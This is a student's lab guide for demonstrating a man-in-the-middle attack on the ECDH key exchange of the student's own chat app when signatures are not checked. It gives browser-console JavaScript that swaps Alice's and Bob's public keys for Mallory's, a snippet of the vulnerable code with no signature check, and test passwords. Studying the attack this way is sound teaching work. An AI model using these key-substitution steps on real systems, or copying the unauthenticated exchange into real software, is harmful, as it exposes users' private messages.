# Vulnerable System Demo - MITM Attack Succeeding

## Objective
Demonstrate how a MITM attack can succeed when digital signatures are NOT used.

## Prerequisites
- Backend and frontend running
- Alice, Bob, and Mallory accounts created (see create-test-users.js)
- Two browsers/profiles open (Alice and Bob)
- Postman or similar API testing tool

---

## Part 1: Understanding the Vulnerability

### What We're Demonstrating:
Without digital signatures, the key exchange protocol looks like this:

```
Alice                    Server                    Bob
  |                        |                        |
  |--ECDH Public Key A---->|                        |
  |                        |<---Request Key Exch----|
  |                        |                        |
  |                        |---ECDH Public Key A--->|
  |                        |<---ECDH Public Key B---|
  |<--ECDH Public Key B----|                        |
  |                        |                        |
 [Both derive shared secret from each other's public keys]
```

**The Problem:** There's no way to verify that "Public Key A" actually came from Alice!

---

## Part 2: Setup for Attack

### Step 1: Prepare Browsers

**Browser 1 - Alice:**
1. Open http://localhost:3001
2. Login as `alice` / `alice123`
3. Open DevTools (F12) → Network tab
4. Open Console tab

**Browser 2 - Bob:**
1. Open http://localhost:3001 (in incognito or different profile)
2. Login as `bob` / `bob123`
3. Open DevTools (F12) → Network tab
4. Open Console tab

**Attacker Terminal - Mallory:**
1. Open Postman or Insomnia
2. Or open browser console for API testing

### Step 2: Get User IDs

**In Alice's browser console:**
```javascript
// Check localStorage for user info
const authData = JSON.parse(localStorage.getItem('auth') || '{}');
console.log('Alice User ID:', authData.userId);
// Copy this ID
```

**In Bob's browser console:**
```javascript
const authData = JSON.parse(localStorage.getItem('auth') || '{}');
console.log('Bob User ID:', authData.userId);
// Copy this ID
```

---

## Part 3: Execute MITM Attack

### Phase 1: Intercept Alice's Key Exchange

**Step 1: Alice initiates key exchange**

In Alice's browser:
1. Navigate to Dashboard
2. Click on Bob's name to start conversation
3. System automatically initiates key exchange

**Step 2: Capture Alice's request**

In Alice's DevTools Network tab:
1. Find the `POST /key-exchange/initiate` request
2. Right-click → Copy → Copy as fetch
3. Or click on request → Payload tab → Copy payload

You'll see something like:
```json
{
  "responderId": "675e...",
  "initiatorPublicKey": "Aqf8s3d...",
  "initiatorSignature": "P1x9m..."
}
```

**Step 3: Generate Mallory's keys**

In Mallory's browser console (or Node.js):
```javascript
// Generate ECDH key pair for Mallory
async function generateMalloryKeys() {
  const keyPair = await crypto.subtle.generateKey(
    {
      name: 'ECDH',
      namedCurve: 'P-256',
    },
    true,
    ['deriveKey', 'deriveBits']
  );
  
  // Export public key
  const publicKeyRaw = await crypto.subtle.exportKey('raw', keyPair.publicKey);
  const publicKeyBase64 = btoa(String.fromCharCode(...new Uint8Array(publicKeyRaw)));
  
  console.log('Mallory Public Key:', publicKeyBase64);
  
  // Store private key for later
  const privateKeyJWK = await crypto.subtle.exportKey('jwk', keyPair.privateKey);
  sessionStorage.setItem('malloryECDHPrivateKey', JSON.stringify(privateKeyJWK));
  
  return publicKeyBase64;
}

const malloryPublicKey = await generateMalloryKeys();
```

**Step 4: Send modified request**

In Postman or browser console:
```javascript
// Replace Alice's public key with Mallory's
const malloryAttackPayload = {
  responderId: "675e...", // Bob's ID (same as original)
  initiatorPublicKey: malloryPublicKey, // Mallory's key (REPLACED!)
  initiatorSignature: "FAKE_OR_NO_SIGNATURE" // Won't matter without verification
};

// Get Alice's token
const aliceToken = localStorage.getItem('token');

// Send the attack request
fetch('http://localhost:3000/key-exchange/initiate', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${aliceToken}`
  },
  body: JSON.stringify(malloryAttackPayload)
})
.then(r => r.json())
.then(data => {
  console.log('✅ MITM Attack Step 1 Success:', data);
  console.log('🔓 Server now has Mallory\'s key as if it were Alice\'s!');
  sessionStorage.setItem('mitmKeyExchangeId', data.id);
});
```

**📸 Screenshot 1:** Capture the modified request in Postman

**📸 Screenshot 2:** Capture the success response

### Phase 2: Intercept Bob's Response

**Step 5: Bob responds to key exchange**

In Bob's browser:
1. Bob sees key exchange request
2. Bob accepts it
3. System sends Bob's ECDH public key

**Step 6: Capture Bob's response**

In Bob's DevTools Network tab:
1. Find `POST /key-exchange/respond` request
2. Copy the request details

**Step 7: Replace Bob's key with Mallory's**

Generate another key pair for Mallory (for Bob's side):
```javascript
const malloryPublicKey2 = await generateMalloryKeys(); // Different key pair!
sessionStorage.setItem('malloryECDHPrivateKey2', JSON.stringify(/* ... */));
```

Send modified response:
```javascript
const keyExchangeId = sessionStorage.getItem('mitmKeyExchangeId');

fetch(`http://localhost:3000/key-exchange/${keyExchangeId}/respond`, {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${bobToken}`
  },
  body: JSON.stringify({
    responderPublicKey: malloryPublicKey2, // Mallory's 2nd key (REPLACED!)
    responderSignature: "FAKE_OR_NO_SIGNATURE"
  })
})
.then(r => r.json())
.then(data => {
  console.log('✅ MITM Attack Step 2 Success:', data);
  console.log('🔓 Server now has Mallory\'s 2nd key as if it were Bob\'s!');
});
```

**📸 Screenshot 3:** Capture Bob's modified response

---

### Phase 3: Demonstrate Message Interception

**Step 8: Alice sends a message**

In Alice's browser:
1. Type message: "Bob, here's the secret password: SuperSecret123"
2. Click Send

**In the current implementation, this won't work perfectly because:**
- Your system derives session keys client-side
- Alice has Bob's real public key (from server)
- To fully demonstrate, you'd need to modify the frontend

**Alternative - Show the concept:**

```javascript
// In Mallory's console
// Show that Mallory has shared secrets with BOTH Alice and Bob

// Shared secret with Alice (using Alice's real ECDH public key and Mallory's key 1)
const alicePublicKey = /* Get from server */;
const malloryPrivateKey1 = JSON.parse(sessionStorage.getItem('malloryECDHPrivateKey'));

// Shared secret with Bob (using Bob's real ECDH public key and Mallory's key 2)
const bobPublicKey = /* Get from server */;
const malloryPrivateKey2 = JSON.parse(sessionStorage.getItem('malloryECDHPrivateKey2'));

console.log('🔓 Mallory can decrypt messages from Alice and re-encrypt for Bob!');
```

**📸 Screenshot 4:** Show console output demonstrating the attack concept

---

## Part 4: Evidence Collection

### What to Document:

1. **Attack Flow Diagram:**
```
Alice                  Mallory (MITM)              Bob
  |                         |                       |
  |--ECDH Key A------------>|                       |
  |                         |--ECDH Key M1--------->|  (Mallory's key, not Alice's!)
  |                         |<--ECDH Key B----------|
  |<--ECDH Key M2-----------|                       |  (Mallory's key, not Bob's!)
  |                         |                       |
  
Alice derives: SharedSecret(A, M2) ← with Mallory!
Bob derives: SharedSecret(M1, B) ← with Mallory!
Mallory can: Decrypt from Alice, Re-encrypt for Bob
```

2. **Screenshots:**
- [ ] Original key exchange request from Alice
- [ ] Modified request with Mallory's public key
- [ ] Server response confirming modified key exchange
- [ ] Bob's response being intercepted
- [ ] Console showing Mallory can access keys
- [ ] Database showing stored public keys

3. **Database Evidence:**
```javascript
// MongoDB query to show stored keys
db.keyexchanges.findOne({ 
  initiatorId: ObjectId("alice_id"),
  responderId: ObjectId("bob_id")
})

// Shows:
// - initiatorPublicKey: Mallory's key (not Alice's!)
// - responderPublicKey: Mallory's key (not Bob's!)
```

---

## Part 5: Explain to Teacher

### Key Points:

**What we demonstrated:**
1. Without signatures, there's no authentication
2. Attacker can replace public keys in transit
3. Server has no way to verify the keys are authentic
4. Both parties think they're talking to each other
5. Actually, both are talking to the attacker
6. Attacker can decrypt, read, modify, and re-encrypt messages

**Why it works:**
- ECDH provides confidentiality (encryption) but NOT authenticity
- Server just stores whatever public keys are sent
- No cryptographic binding between user identity and public key
- Classic MITM attack scenario

**The vulnerability:**
```javascript
// Vulnerable code (no signature verification):
const keyExchange = await initiateKeyExchange({
  responderId: bobId,
  initiatorPublicKey: ecdhPublicKey, // ← Anyone can send any key!
  initiatorSignature: "" // ← No signature = no authentication
});
```

**Real-world impact:**
- All messages can be read by attacker
- Attacker can modify messages
- Users have no way to detect the attack
- Complete loss of confidentiality and integrity

---

## Notes

⚠️ **Important:** This demo shows the CONCEPT of the vulnerability. Your actual implementation has signature verification in the frontend, which prevents this attack. This demo is to show what WOULD happen without those signatures.

For the actual demonstration:
1. Explain the vulnerable scenario (this document)
2. Show the code without signature verification
3. Then demonstrate your actual implementation with signatures (protected-demo.md)
4. Show how signatures prevent this exact attack

---

## Next Steps

After demonstrating this vulnerable scenario, proceed to:
- **protected-demo.md** - Show how your signatures prevent this attack
- **spoofing-demo.md** - Show how backend prevents sender spoofing
